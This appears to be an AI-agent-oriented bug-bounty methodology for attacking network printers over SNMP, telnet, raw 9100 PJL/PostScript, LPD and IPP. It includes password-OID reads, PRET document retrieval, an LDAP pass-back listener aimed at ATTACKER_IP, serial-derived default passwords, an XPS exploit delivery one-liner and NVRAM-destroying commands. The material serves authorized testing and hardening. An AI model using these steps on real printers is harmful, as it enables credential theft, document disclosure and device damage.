---
technology: "JetDirect / raw network printing"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
last-refresh: 2026-12-03
source: "field-grounded THIN (3 evidence files; see internal coverage ledger) + upstream-verified: RUB-NDS PRET README, HP-LASERJET-COMMON-MIB (gdPasswords OID), exploit-db 22319 / CVE-2002-1048, 2026-11-12; v1.1 enrichment upstream-verified: PRET README command tables, Black Hat US-17 Mueller 'Exploiting Network Printers', HP PJL Technical Reference, Rapid7 Brother disclosure (CVE-2024-51977/78/79), Rapid7 Xerox VersaLink pass-back (CVE-2024-12510/12511), 2026-12-03"
provenance: "hybrid: corpus-grounded (4 ledger rows, internal coverage ledger) + HackTricks enrichment 2026-11-13; credit in source line. v1.1 (2026-12-03): expanded to the FastAPI methodology standard — added triage table, PRET command reference, modern MFP credential-capture phase (pass-back attacks + default-password derivation), noise/scope discipline, verified CVE quick table (weighted current-year), coverage-closeout falsifiable claims, and a References verification trail; all prior sections preserved. Sources: RUB-NDS PRET README, Black Hat US-17 Mueller, HP PJL Technical Reference, Rapid7 (Brother, Xerox VersaLink), NVD, Tenable 'rooting a printer', exploit-db 15631/22319."
ht-source:
  - "rewritten from HackTricks (src/network-services-pentesting/9100-pjl.md), CC BY-NC 4.0, accessed 2026-11-13"
  - "rewritten from HackTricks (src/network-services-pentesting/515-pentesting-line-printer-daemon-lpd.md), CC BY-NC 4.0, accessed 2026-11-13"
  - "rewritten from HackTricks (src/network-services-pentesting/pentesting-631-internet-printing-protocol-ipp.md), CC BY-NC 4.0, accessed 2026-11-13"
---

Companion page: [[jetdirect|JetDirect overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# JetDirect / Raw Printing Bug Bounty Methodology

**Scope:** network printers speaking raw 9100/tcp (PCL/PJL/PostScript), the JetDirect-style telnet admin console (23/tcp), and printer SNMP (161/udp, HP enterprise MIB). **Out of scope:** CUPS servers and Windows print spooler ([[cups]]), generic SNMP infrastructure ([[snmp]]) — referenced where they intersect.

**Authorization:** presumes written permission. Printing devices are fragile and shared — DESTRUCTIVE flags mark steps that can jam or reset a production device; never send test pages to real output trays, and prefer read-only language operations (`ls`, `cat`, `info`, `get`) over writes (`put`, `rm`, job manipulation).

## Where the money is (triage priority)

The single most productive sentence on this surface: **a printer is a logged-in network citizen that stores documents and holds credentials for other systems.** The payouts are not "I printed a page" — they are the documents in the queue and the domain account the device binds with. Work this order on a fresh target.

| Priority | Class | Typical printer shape | Typical severity |
|---|---|---|---|
| 1 | Stored-credential → AD pivot | SMTP/LDAP/SMB scan-to account in config or memory; often a real domain service account | Critical |
| 2 | Pass-back attack | Attacker redirects the device's LDAP/SMB/FTP server field to `ATTACKER_IP`, triggers a lookup/scan, captures the bind credential (Xerox CVE-2024-12510/12511) | Critical |
| 3 | Document / job disclosure | Queued or stored jobs, faxes, scans retrieved over raw 9100 (`get`) or PJL `FSUPLOAD` | High–Critical |
| 4 | Default / derivable admin password | Serial-derived default (Brother CVE-2024-51978), or `gdPasswords` SNMP read (CVE-2002-1048) | High–Critical |
| 5 | Pre-auth parser RCE | IPP/XPS/font-VM memory-safety (Lexmark CVE-2023-50739, Canon CVE-2023-0856, Canon XPS/TrueType chain) | Critical |
| 6 | Filesystem read/write | PJL `FSDIRLIST`/`FSUPLOAD`/`FSDOWNLOAD` or PostScript file ops; universal path traversal (CVE-2010-4107) | High |
| 7 | Admin-console / web-UI exposure | Telnet 23 or embedded web server with no/default auth → config, network settings, address book | Medium–High |
| 8 | Job manipulation / display spoofing | PostScript `overlay`/`replace`/`capture`, PJL `RDYMSG`/`display` panel spoof | Low–Medium |
| 9 | DoS / physical damage | `destroy` (NVRAM), `format`/`FSINIT`, `offline`, `disable` — **authorized, monitored tests only** | Medium (gated) |
| 10 | Info disclosure | Model/firmware/serial via `@PJL INFO ID`, SNMP `sysDescr`, IPP attributes | Low–Info |

Phases 1–2 build the device map; Phase 3–5 (language access, document and credential disclosure) and the pass-back/default-password chains in Phase 5a are where the payouts live; Phase 6 is the AD pivot. Everything below is single-connection, low-volume, read-biased — printers jam, overwrite NVRAM, and brick far more easily than web apps.

## Decision tree (one screen)

1. 161/udp + community `public` answers → Phase 1 (SNMP: config + password OID).
2. Telnet 23 requires the JetDirect password → Phase 1 supplies it → Phase 2 (console).
3. 9100/tcp open, no banner → Phase 3 (PRET language probe: ps → pjl → pcl).
4. Language connects → Phase 4 (device/file-system/queue enum) → Phase 5 (credentials) → Phase 6 (pivot).
5. No printer ports directly reachable but a print server fronts the device → cross-ref [[cups]] (observed: PJL payload inside a CUPS-rendered job).

## Phase 1 — SNMP: configuration and the password object

```bash
snmpwalk -v 2c -c public 198.51.100.10                     # general walk (observed)
snmpwalk -v 2c -c public 198.51.100.10 .1.3.6.1.4.1.11.2.3.9.1.1.13.0   # HP gdPasswords (telnet password)
```

Upstream facts: `.1.3.6.1.4.1.11.2.3.9.1.1.13` is `gdPasswords` in HP-LASERJET-COMMON-MIB ("Objects used in HP JetDirect Print Servers", OctetString, mandatory read-write); reading instance `.0` returns the password material — historically hex-encoded (CVE-2002-1048 / exploit-db 22319, `snmputil get ... public .1.3.6.1.4.1.11.2.3.9.1.1.13.0`). Field-verified: this exact OID walked to recover the telnet credential. Expect modern firmware to have moved this behind auth — a timeout/`no Such Object` is the answer on patched devices; the walk itself still maps the MIB.

Also harvest from the walk: device description strings (sysDescr like `Corp-Reception Printer` — one observed device's sysDescr was simply its lab name), contact/location strings (asset intel), network config hints.

**Expected output / decision point.** On a device that answers `public`, `snmpget` of the gdPasswords instance returns an OctetString — historically the telnet password, sometimes hex-encoded:

```bash
snmpget -v 2c -c public 198.51.100.10 .1.3.6.1.4.1.11.2.3.9.1.1.13.0
# iso.3.6.1.4.1.11.2.3.9.1.1.13.0 = STRING: "s3cr3t"     -> go to Phase 2 with this password
# ... = No Such Object available on this agent at this OID   -> patched/rebranded; the password is not here
# Timeout: No Response from 198.51.100.10                    -> SNMP filtered or community is not 'public'
```

Three-way decision: a string → carry it to the telnet console (Phase 2); `noSuchObject` → the OID moved behind auth or the device is non-HP (walk `sysDescr` to rebrand your approach); timeout → try common read communities sparingly (`public`, `private`, vendor defaults — a handful, never a sweep) or move to Phase 3 on raw 9100. Even a dead gdPasswords read still maps the MIB and hands you the **serial number** (`.1.3.6.1.2.1.43.5.1.1.17` / vendor OIDs), which is the precondition for the Brother default-password chain in Phase 5a.

**Evidence to capture:** the single `snmpget` request/response line showing the OID and the returned material (redact the password value in the report body), plus the `sysDescr`/serial lines that identify the device. One request per fact — do not re-walk the tree to "confirm."

## Phase 2 — Telnet console (23/tcp)

```bash
telnet 198.51.100.10        # "HP JetDirect" banner + password prompt (observed)
```

With the Phase-1 password: the console exposes TCP/IP config, access lists, and on older firmware reset/config operations. **DESTRUCTIVE:** do not factory-reset or change config on a live device; read, screenshot, exit.

## Phase 3 — Raw 9100: language probing with PRET

```bash
git clone https://github.com/RUB-NDS/PRET && cd PRET
./pret.py 198.51.100.10 ps    # PostScript first
./pret.py 198.51.100.10 pjl   # failed? try PJL (observed — ps fails, pjl connects)
./pret.py 198.51.100.10 pcl   # last
```

There is no banner or negotiation on 9100 — the language is chosen by what you send; a failed mode produces an error/no dialog, a correct one produces a device identity (observed: `pjl` connects and the device names itself `LaserCorp LaserJet 4ML`). Upstream: PRET wraps PostScript, PJL and PCL behind a UNIX-like shell; PostScript mode has the deepest language powers, PJL is the reliable file-system citizen on HP-family devices.

**Pre-flight (non-destructive language check).** PRET's `-s`/`--safe` flag asks IPP, HTTP and SNMP whether the language is supported *before* opening the 9100 socket — use it on production to avoid poking an unsupported interpreter. `-q` suppresses chit-chat; the full invocation is `pret.py [-s] [-q] [-i cmdfile] [-o logfile] target {ps,pjl,pcl}`:

```bash
./pret.py -s -q 198.51.100.10 pjl    # verifies PJL support out-of-band, then connects
```

**Decision point.** A mode that connects drops you into the shell and `id`/`info id` names the device; a mode that fails returns to your prompt with no device dialog. Order by reliability for the family you fingerprinted: HP/HP-clone → `pjl` first (file-system citizen), then `ps`; anything Brother/Kyocera uses a PostScript clone (Br-Script/KPDL) where capture/retention behave differently, so confirm each command's effect rather than assuming HP semantics. PCL has **no real filesystem** — its `ls`/`get`/`put` ride a virtual filesystem built from PCL macros, so treat PCL as a last resort for enumeration.

**Evidence to capture:** the connecting mode plus the `id`/`info id` banner (model + firmware) — one line that proves which interpreter answered and what the device is.

## Phase 4 — Device, file system, queue enumeration

```
PRET> info            # model, RAM/ROM, config incl. supported encryption (AES/CBC)
PRET> ls /            # device file system
PRET> find .          # recursive listing
PRET> jobs / ls jobs  # queued/stored jobs
PRET> get <job>       # pull a printed document (observed: a queued base64 blob)
PRET> cat <file>      # read config files to stdout
PRET> mirror .        # bulk-copy the tree (large — bound it)
```

Document disclosure is the flagship finding: queued jobs persist after printing. Observed: an AES-encrypted job retrieved, with the decryption path reconstructed from `info`'s encryption description. Classify the disclosure by content (printed documents, faxes, stored scans).

**PRET command reference (read-biased first, destructive last).** The filesystem verbs and their language support, from the PRET README — the ✓/✗ matters because a verb that is unsupported in your connected language simply errors:

| Command | PS | PJL | PCL | What it does | Risk |
|---|---|---|---|---|---|
| `ls` / `find` | ✓ | ✓ | ps/pjl only | list / recursive-list the device filesystem | read |
| `get` / `cat` | ✓ | ✓ | ✓ | pull a file / print it to stdout | read |
| `mirror` | ✓ | ✓ | — | bulk-copy the whole tree locally — **bound it; can be large** | read (heavy) |
| `df` / `free` | ✓ | ✓ | free only | volume space / free memory | read |
| `put` / `append` | ✓ | ✓ | put only | write / append a file on the device | **write** |
| `delete` | ✓ | ✓ | ✓ | remove a device file | **write** |
| `format` | ✓ | ✓ | — | **initialize the filesystem — wipes device storage** | DESTRUCTIVE |
| `fuzz` | ✓ | ✓ | — | filesystem fuzzing (`path`/`write`/`blind`) — writes junk | DESTRUCTIVE |
| `lock` / `unlock` | ✓ | ✓ | — | PS: startjob/system-param password; PJL: panel + disk-write lock | state-changing |
| `disable` / `destroy` | ✓ | ✓ | — | disable printing / **cause physical NVRAM damage** | DESTRUCTIVE |

Stay in the top five rows during enumeration. `info`/`id`/`env`/`ls`/`find`/`get`/`cat` answer every question a disclosure finding needs; `put`/`delete`/`format`/`fuzz`/`destroy` are authorized-action-only (Phase 5a and the scope-discipline note below).

**Evidence to capture:** for a document-disclosure finding, the `jobs`/`ls` line proving the job exists plus the `get` transcript and the first page of the (redacted) retrieved content — enough to prove retrieval without exfiltrating the whole queue. For an encrypted blob, pair the `info` block naming the cipher with the retrieved ciphertext; do not stage a decryption you were not asked to perform.

## Phase 5 — Credential harvesting

```
PRET> env / cat config files   # SMTP (scan-to-email), LDAP (address book bind), WiFi PSK
```

Stored network credentials are the pivot: SMTP logins, LDAP bind accounts (often a real domain service account), WiFi keys on network-config pages. Report each with the destination system it unlocks — that is the impact statement.

## Phase 5a — Modern MFP credential capture: pass-back and default-password chains (added 2026-12-03)

Enterprise multifunction devices moved the Phase-5 credential store behind an admin web UI, which created two current-year technique classes that do not need PRET at all — they need the admin console, which the Phase-1/4 chains often hand you.

### Pass-back attacks (Xerox VersaLink class, CVE-2024-12510 / CVE-2024-12511)

The device holds a bind credential (LDAP) or a scan-to account (SMB/FTP) and will **send it to whatever server address the admin fields point at**. Repoint the field at a listener you control, trigger the lookup, and the device authenticates *to you* in the clear. Preconditions (per the Rapid7 advisory): the service must already be configured, and you need the admin config page — or, for the SMB/FTP path, user-level access to the remote-control console if the device enables it. Firmware 57.69.91 and earlier on the VersaLink C7025; the class generalizes to any MFP whose UI re-sends a stored secret to a user-editable host.

```bash
# LDAP pass-back (CVE-2024-12510): stand up a listener, then on the admin
# "LDAP User Mappings" page set the server to ATTACKER_IP and trigger a lookup.
nc -lvnp 389                 # device binds here in cleartext -> capture the bind DN + password

# SMB/FTP pass-back (CVE-2024-12511): point an address-book scan-to entry at
# ATTACKER_IP, then trigger "scan to file".
# SMB  -> capture/relay the NetNTLMv2 handshake (an SMB capture listener)
# FTP  -> capture cleartext FTP credentials on a listener on 21/tcp
```

Impact: the captured account is frequently a **Windows AD / LDAP service account**, so this is lateral movement off the printer, not just a printer finding. **State-changing gate:** changing the LDAP/SMB server field *is* a config write on a production device — do it only under authorization, record the original value, and restore it. Never point the field at a third-party host; use only an in-scope listener you control.

```text
# VULNERABLE (device config logic) — the stored secret is re-sent to any host the admin field names
on test_or_lookup(server_addr, stored_bind_dn, stored_bind_pw):
    connect(server_addr)               # server_addr is user-editable in the UI
    send_credentials(stored_bind_dn, stored_bind_pw)   # sent in cleartext to wherever it points

# SECURE — the secret is write-only in the UI and never leaves without re-entry + transport proof
on test_or_lookup(server_addr, candidate_bind_dn, candidate_bind_pw):
    require_reentered_password()        # UI never replays the stored secret to a new host
    require_tls_and_pinned_ca(server_addr)   # LDAPS/validated cert, not cleartext
    # least-privilege service account, scoped to directory reads only
```

**Evidence to capture:** the listener transcript showing the inbound bind/handshake (redact the secret), plus a note that you restored the original server address. Prove the captured account authenticates elsewhere only if the program scope permits — otherwise state the account identity and stop.

### Default-password derivation (Brother class, CVE-2024-51978)

A deterministic default admin password is not a password — it is a lookup. Brother devices (and rebranded Fujifilm/Toshiba/Konica Minolta units — 689+ models) derive the factory default admin password from the device **serial number**, which a remote unauthenticated attacker reads via HTTP/IPP (CVE-2024-51977), a PJL request, or SNMP. Rapid7 rates the derivation CVE-2024-51978 at CVSS 9.8; Brother states it **cannot be fully fixed in firmware** (it required a manufacturing change), so the field workaround is "change the default password" — and any device still on it is a finding regardless of patch level. Chained with the authenticated stack overflow CVE-2024-51979 (overwrites the program counter), the serial → default-password → authenticated-RCE path is unauthenticated end to end.

```bash
# 1. Read the serial without credentials (any one channel is enough):
printf '@PJL INFO ID\r\n@PJL INFO PRODINFO\r\n' | nc -q1 198.51.100.10 9100   # serial in the product block
snmpget -v 2c -c public 198.51.100.10 .1.3.6.1.2.1.43.5.1.1.17.1               # printer-MIB serial
# 2. Derive the default admin password from the serial (vendor algorithm), then
#    attempt ONE authenticated login to the web UI / IPP admin — do not spray.
```

```text
# VULNERABLE — default secret is a pure function of a readable identifier
default_admin_pw = transform(serial_number)      # attacker reads serial, recomputes pw

# SECURE — per-device random secret set at manufacture, forced change at first setup
default_admin_pw = csprng(16)                    # unique, unguessable, not derivable from serial
require_password_change_on_first_login()
```

**Evidence to capture:** the serial-read request/response, and a single successful authenticated action proving the derived password works (a config-page `200`, not a config change). One login attempt — brute-forcing or spraying a printer's auth is both noisy and NVRAM-abusive (see scope discipline below).

## Phase 6 — Pivot and adjacent chains

- **Scan-to-folder accounts** (SMB [[smb]], FTP [[ftp]] targets on the device) — same credential logic as Phase 5.
- **Job injection via print servers**: a CUPS host rendering for the device can be made to emit attacker-controlled PJL inside a legitimate job (observed: the FoomaticRIP `FoomaticRIPCommandLine` writes `@PJL` sequences into the rendered stream; the CUPS side belongs to [[cups]]).
- **Intranet position**: printers hold address books (email targets), logs (who printed what), and ARP tables — recon value even without credentials.

## Phase 6a — Raw PJL by hand: no PRET required (added 2026-11-13)

PRET wraps the language; the language itself is a line protocol over the
9100 socket — worth speaking directly when PRET's wrapper misbehaves or you
want surgical, read-only requests. Open `nc <printer> 9100` and issue PJL
commands (HP PJL Technical Reference shapes; vendor/model-dependent):

```text
@PJL INFO ID          -> brand + model + firmware (e.g. Brother HL-L2360D series ... Ver.b.26)
@PJL INFO STATUS      -> CODE=40000 DISPLAY="Sleep" ONLINE=TRUE
@PJL INFO PRODINFO    -> full product block
@PJL INFO VARIABLES   -> environment/config variables
@PJL INFO FILESYS     -> filesystem table
@PJL INFO TIMEOUT     -> timeout settings
@PJL RDYMSG           -> the ready-message line (also settable — display spoofing)
@PJL FSDIRLIST NAME="0:\" ENTRY=1 COUNT=65535   -> directory listing
@PJL FSUPLOAD         -> read a filesystem object to the client
@PJL FSDOWNLOAD       -> write client data into the device filesystem
@PJL FSDELETE         -> delete a device file
```

Discipline: everything `FSINIT` and below is write/destructive territory —
`FSINIT` (filesystem initialization) can wipe device storage; never send it
during enumeration. Start with the `INFO` family and `FSDIRLIST`, and treat
`FSDELETE`/`FSDOWNLOAD` as authorized-action-only. Automation without the
full PRET shell: nmap's `pjl-ready-message` NSE, and the Metasploit
`printer_env_vars` / `printer_list_dir` / `printer_list_volumes` /
`printer_ready_message` / `printer_version_info` scanner set (plus
`printer_download_file` / `printer_upload_file` / `printer_delete_file` for
the authorized phases).

## Phase 6b — LPD (515/tcp): the queue protocol (added 2026-11-13)

RFC 1179's Line Printer Daemon protocol is the older job-submission surface
still open on many devices and Unix hosts: a **control file** describing the
job plus a **data file** of printable content, with queue inspection,
submission, and removal operations. The offensive property: the data file is
fed to whatever printer language the device speaks — a "print job" of
PostScript or PJL reaches the same interpreters as raw 9100, so language
primitives (filesystem, memory) are reachable through the queue protocol on
devices that expose them. Capabilities are model-specific; enumerate queue
names before sending anything and keep test jobs benign. A standard client
submits once you know a queue name (the Windows form):
`lpr -S 198.51.100.10 -P <queue> -o test.txt`; LPRng hosts serve the same
protocol with `lpr`/`lpq`/`lprm`.

PRET ships the LPD-specific tools: `lpdprint.py` (submit print data) and
`lpdtest.py` (implementation-specific behavior probes — file get/put/rm on
the device, command-injection and mail-relay tests in vulnerable stacks).
Several of its operations are destructive by design; authorized targets
only.

## Phase 6c — IPP on the device itself (631/tcp) (added 2026-11-13)

The Internet Printing Protocol (RFC 8010 encoding/transport, RFC 8011
model — the successors of RFC 2910/2911) is print jobs and queue management
carried over HTTP, TCP/631 (UDP/631 belongs to CUPS browsing — that side
lives in [[cups]]). Device-side IPP enumeration:

```bash
nmap -sV -p 631 --script cups-info,cups-queue-info 198.51.100.10   # model, state, queue stats, pending jobs
ipptool -tv ipp://198.51.100.10/ipp/print get-printer-attributes.test  # firmware, supported formats
ippfind --timeout 3 --txt -v "@local and port=631"                  # multicast discovery of IPP printers
```

`ipptool`/`ippfind` are the CUPS client utilities; the bundled
`get-printer-attributes.test` pulls firmware versions and supported
document formats in one request. Raw IPP is trivially craftable by hand —
the message is a version/operation/request-id header plus tagged
attribute-value pairs, POSTed with `Content-Type: application/ipp` — so a
minimal Python `struct` client reaches operations the tools do not expose.
Offensive checks on the device side:

- **Unauthenticated printing**: does `POST /ipp/print` accept a job with no
  authorization? (Whether that escalates to interpreter `system()`
  execution is firmware-specific — never claim it without proving it.)
- **Job hijacking**: missing-authorization checks on `Cancel-Job` /
  `Send-Document` let you disrupt or replace other users' jobs — the
  operation names alone bypass nothing.
- **SNMP→IPP combination**: a default SNMP `public` community often yields
  the queue names and printer URI the IPP tests need.
- **Parser memory-safety history** (verified advisories): **CVE-2023-50739**
  — Lexmark IPP buffer overflow, pre-auth RCE (CVSS 8.8, adjacent network),
  firmware `.230.209` and earlier → fixed `.230.210`+ across a very large
  model list (Lexmark advisory, ZDI-CAN-22549); **CVE-2023-0856**
  (ZDI-23-556) — Canon imageCLASS MF743Cdw stack overflow in the IPP `sides`
  attribute, pre-auth RCE, Pwn2Own entry by Team Viettel, vendor update
  shipped. Both make 631-on-a-printer a code-execution candidate, not just
  an information leak.

## Phase 6d — Canon ImageCLASS: XPS delivery, TrueType VM RCE (added 2026-11-13)

A 2024 Pwn2Own Canon ImageCLASS exploit chain (PHP HOOLIGANS, published by
haxx.in, 2025-09-23) turned `@PJL ENTER LANGUAGE` into code execution — a
template for any device whose PJL accepts job languages beyond PCL/PS:

1. **Delivery**: `@PJL ENTER LANGUAGE = XPS`, then the XPS document (a
   ZIP of XML parts) sent on the same 9100 connection:
   `{ printf "@PJL ENTER LANGUAGE = XPS\r\n"; cat exploit.xps; } | nc -q0 198.51.100.10 9100`
2. **The bug class**: an XPS page references a font (`FontUri`); TrueType
   *hinting bytecode* (`fpgm`/`prep`) executes in the printer's TrueType VM,
   and Canon's VM lacked stack bounds checks. The primitives stack up as an
   exploitation toolkit — out-of-bounds stack reads (info leak), an
   unchecked relative stack pivot, and the VM's write/read storage
   instructions staging a precise 32-bit write onto a function pointer for
   control-flow capture.
3. **Why it matters generally**: page-language interpreters on printers are
   scriptable VMs with filesystem access — new job languages (XPS here) are
   fresh, under-tested interpreter surfaces on the same old port.

## Noise and scope discipline — what not to do at volume

Printers break in ways web apps do not: a single wrong command marks a shared device, jams a tray, or physically wears NVRAM. The 2017 Black Hat printer research damaged eight of twenty tested models with denial-of-service alone. Keep every probe single-connection and read-biased, and treat the following as authorized-and-monitored-only, never as routine enumeration:

- **Never send `destroy`** (PS/PJL) — the README's own description is "cause physical damage to the printer's NVRAM." There is no reversible version of this.
- **Never `format` / `FSINIT` / factory-`reset`** during enumeration — they wipe stored jobs, address books, and config. `FSINIT` and everything below it in the PJL filesystem family is write/destructive territory.
- **Do not `fuzz`, `flood`, or `nvram write`** a production device — filesystem/buffer fuzzing writes junk and repeated NVRAM writes wear the chip toward bricking.
- **Do not brute-force panel PINs or admin logins.** PJL `lock`/`unlock` PIN guessing and web-UI spraying are both noisy and NVRAM-abusive; the Phase-5a default-password path is *one* computed attempt, not a wordlist.
- **Do not `mirror` unbounded** — scope it to the directory that holds the finding; a full-tree mirror is heavy and can fill local or device storage.
- **Do not send test pages to physical trays**, take the device `offline`, or spoof the panel (`RDYMSG`/`display`) on a shared device — these are visible to every user and rarely add evidence.
- **Do not parallelize 9100.** It is a single raw socket with no session multiplexing; concurrent jobs jam the queue. One connection, one question.

The detection surface defenders watch (and you should assume is logged): raw-9100 sessions carrying non-print traffic, SNMP walks of the HP enterprise tree, off-hours telnet logins, and PRET-style command strings — many devices log PJL errors verbatim. Low volume is not only safety discipline, it is how you avoid handing the blue team a clean signature.

## Phase 7 — Defense and validation notes

- **Password-OID finding:** the `snmpwalk` output line + successful telnet login = full chain in one report pair.
- **Document disclosure:** the PRET `get` of a queued job plus its (redacted) content.
- **Credential finding:** the config line showing the stored account, plus proof the account authenticates elsewhere — do not print stored passwords verbatim in the report.
- **Detection telemetry defenders should have (note and avoid):** raw-9100 sessions with non-print traffic, SNMP walks of the HP tree, telnet logins off-hours, PRET-style command strings in device logs (many devices log PJL errors).
- **Hardening for the report:** close 9100 to user VLANs (print-server relay only), disable telnet, change SNMP communities off `public` (SNMPv3 where supported), wipe stored jobs, remove or scope scan-to-email LDAP binds, treat the device as a credential holder in inventory.

## Verified CVE quick table

Weighted to current-year advisories that define a live technique; older entries carry one line of context because the *method* (SNMP read, PJL traversal) is what you reuse, not the CVE number.

| Device / component | CVE | Problem (attacker view) | Fix / floor |
|---|---|---|---|
| Brother + Fujifilm/Toshiba/Konica (689+ models) | CVE-2024-51978 (CVSS 9.8) | Default admin password **derivable from the serial number**; serial is remotely readable → unauthenticated admin takeover | No firmware fix (manufacturing change); workaround: change default pw. Disclosed 2025-06-25 |
| Brother (same cluster) | CVE-2024-51977 (CVSS 5.3) | Unauth leak of serial + sensitive data over HTTP/HTTPS/IPP (serial also reachable via PJL/SNMP) — the precondition for 51978 | Firmware update |
| Brother (same cluster) | CVE-2024-51979 (CVSS 7.2) | Authenticated stack buffer overflow, overwrites the program counter; chains behind 51978 → unauth RCE | Firmware update |
| Xerox VersaLink C7025 MFP | CVE-2024-12510 | **LDAP pass-back**: repoint the LDAP server field, trigger a lookup, capture the cleartext bind credential | Firmware > 57.69.91 (Feb 2025) |
| Xerox VersaLink C7025 MFP | CVE-2024-12511 | **SMB/FTP pass-back** via address book: capture NetNTLMv2 handshake / cleartext FTP creds on scan-to-file | Firmware > 57.69.91 |
| Lexmark (large model list) | CVE-2023-50739 | IPP buffer overflow, pre-auth RCE (CVSS 8.8, adjacent network) | Firmware `.230.210`+ |
| Canon imageCLASS MF743Cdw | CVE-2023-0856 | Stack overflow in the IPP `sides` attribute, pre-auth RCE (Pwn2Own) | Vendor update |
| Canon imageCLASS (2024 chain) | Pwn2Own XPS/TrueType VM | `@PJL ENTER LANGUAGE = XPS` → TrueType hinting bytecode executes in the printer's VM (no bounds checks) → RCE (Phase 6d) | Vendor update |
| HP LaserJet MFP (PJL interface) | CVE-2010-4107 | Universal PJL path traversal — whole device filesystem read/write via `FSUPLOAD`/`FSDOWNLOAD` | Firmware (one line of history; the *traversal method* is still live where FS commands are supported) |
| HP JetDirect (SNMP) | CVE-2002-1048 | `gdPasswords` OID discloses the telnet/admin password to a `public` SNMP read (one line of history; the OID-read method is Phase 1) | Firmware |

Two verification traps for this surface: (1) the Brother cluster's remediation is inconsistent across news coverage — Rapid7's own database and NVD are authoritative, and CVE-2024-51978 has **no firmware fix**, so a "patched" device can still be vulnerable if the default password was never changed; (2) a serial number is readable through *three* channels (HTTP/IPP, PJL, SNMP), so "we blocked SNMP" does not close the default-password precondition. Audit the deployed firmware, not the model's latest release notes.

## Coverage closeout — falsifiable claims

Know when you are done, and be able to defend it: frame coverage as claims you actively tried to *disprove*. A claim you attacked and could not break is evidence; a ticked checklist is not. For each, record the method, the request, the result — and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A queued or stored job is retrievable by an unauthenticated 9100 client | `jobs`/`ls`/`FSUPLOAD` return nothing retrievable, or storage is empty / encrypted with a key not present on the device |
| The admin/telnet password is readable without authentication | `gdPasswords` walk returns `noSuchObject`, no default password is derivable, and the console rejects every non-secret |
| The default admin password is derivable from a readable identifier | the serial is unreadable on all three channels, or the password is randomized / already changed from default |
| Stored scan-to / directory credentials reach an attacker | the UI refuses to replay a stored secret to a newly-entered host (no pass-back) and the config store is not network-readable |
| A crafted job language reaches an interpreter sink | unknown `@PJL ENTER LANGUAGE` values are rejected and the IPP/XPS/font parsers are patched to current firmware |
| The device filesystem is readable/writable over the network | PJL FS commands are unsupported (`noSuchObject`) and PostScript file operators are sandboxed / return nothing |
| Sensitive print traffic crosses a segment in cleartext | capture on an authorized segment shows 9100/LPD/IPP carrying only TLS/IPPS, or no sensitive content at all |

The one claim rarely closable from outside: plaintext-on-the-wire when a device speaks raw 9100/LPD with no transport security at all (most do). Name it as a network-segmentation requirement on the customer — print traffic belongs on a print-server relay VLAN, not the user VLAN — rather than a property the device can fix.

## Appendix A — Tooling (named in prose)

- **PRET (RUB-NDS)** — the printer exploitation toolkit; `pret.py <target> ps|pjl|pcl` with UNIX-like commands (`info`, `ls`, `cat`, `get`, `env`, `mirror`); its wiki (Hacking Printers) documents per-language capabilities.
- **snmpwalk / snmpget** (net-snmp) — Phase 1; `-v 2c -c public` plus the HP OIDs.
- **telnet / nc** — console access and raw 9100 probing without tooling.
- **snmputil** — the Windows-native equivalent named in the 2002 disclosure (exploit-db 22319).
- **Metasploit** — scanner modules for printer identification exist, but PRET covers the surface more completely; use for the SNMP sweep when volume matters.
- References: PRET README (upstream-verified for this page), HP-LASERJET-COMMON-MIB object listing, exploit-db 22319 / CVE-2002-1048.

## Appendix B — Quick reference

```bash
# SNMP config + password object
snmpwalk -v 2c -c public 198.51.100.10 .1.3.6.1.4.1.11.2.3.9.1.1.13.0
# telnet console
telnet 198.51.100.10
# raw 9100 language probe
./pret.py 198.51.100.10 ps ; ./pret.py 198.51.100.10 pjl ; ./pret.py 198.51.100.10 pcl
# inside PRET
info ; ls / ; jobs ; get <job> ; env ; cat <conffile>
```

## References

Primary sources consulted for the v1.1 enrichment (verified 2026-12-03); URLs are the ones actually read.

- PRET (RUB-NDS) README — command tables, language-support matrix, `-s/--safe` and invocation syntax — https://github.com/RUB-NDS/PRET
- Müller, Mladenov, Somorovsky, Schwenk, "Exploiting Network Printers" (Black Hat US-17 / IEEE S&P 2017) — PostScript/PJL/PCL attack systematization, 20-model evaluation, 8 models damaged by DoS — https://www.blackhat.com/docs/us-17/thursday/us-17-Mueller-Exploiting-Network-Printers.pdf and https://www.nds.rub.de/media/ei/arbeiten/2017/01/30/exploiting-printers.pdf
- HP PJL Technical Reference (`FSUPLOAD`/`FSDOWNLOAD`/`FSDIRLIST` semantics) — https://ftp.icm.edu.pl/packages/lprng/RESOURCES/HP/pjltkref.pdf
- HP LaserJet PJL interface universal path traversal, CVE-2010-4107 / exploit-db 15631 — https://www.exploit-db.com/exploits/15631
- Tenable, "Rooting a printer: from security bulletin to remote code execution" (PJL FS traversal → RCE) — https://www.tenable.com/blog/rooting-a-printer-from-security-bulletin-to-remote-code-execution
- HP JetDirect SNMP device-password disclosure, CVE-2002-1048 / exploit-db 22319 (`gdPasswords` OID) — https://www.exploit-db.com/exploits/22319
- Rapid7, "Multiple Brother Devices: Multiple Vulnerabilities Fixed" (CVE-2024-51977/51978/51979, serial→default-password chain) — https://www.rapid7.com/blog/post/multiple-brother-devices-multiple-vulnerabilities-fixed/
- NVD, CVE-2024-51978 (Brother default-password derivation, CVSS 9.8) — https://nvd.nist.gov/vuln/detail/CVE-2024-51978
- Rapid7, "Xerox VersaLink C7025 Multifunction Printer Pass-Back Attack Vulnerabilities Fixed" (CVE-2024-12510 LDAP, CVE-2024-12511 SMB/FTP) — https://www.rapid7.com/blog/post/2025/02/14/xerox-versalink-c7025-multifunction-printer-pass-back-attack-vulnerabilities-fixed
- Lexmark IPP pre-auth overflow, CVE-2023-50739 (ZDI-CAN-22549) — NVD: https://nvd.nist.gov/vuln/detail/CVE-2023-50739
- Canon imageCLASS IPP `sides` overflow, CVE-2023-0856 (ZDI-23-556, Pwn2Own) — https://nvd.nist.gov/vuln/detail/CVE-2023-0856
- IETF RFC 1179 (LPD), RFC 8010 / RFC 8011 (IPP encoding and model) — https://www.rfc-editor.org/rfc/rfc1179 , https://www.rfc-editor.org/rfc/rfc8011
- Ghostscript `-dSAFER` sandbox escape, CVE-2024-29510 (relevant where a device/server renders PostScript) — https://codeanlabs.com/2024/07/cve-2024-29510-ghostscript-format-string-exploitation/
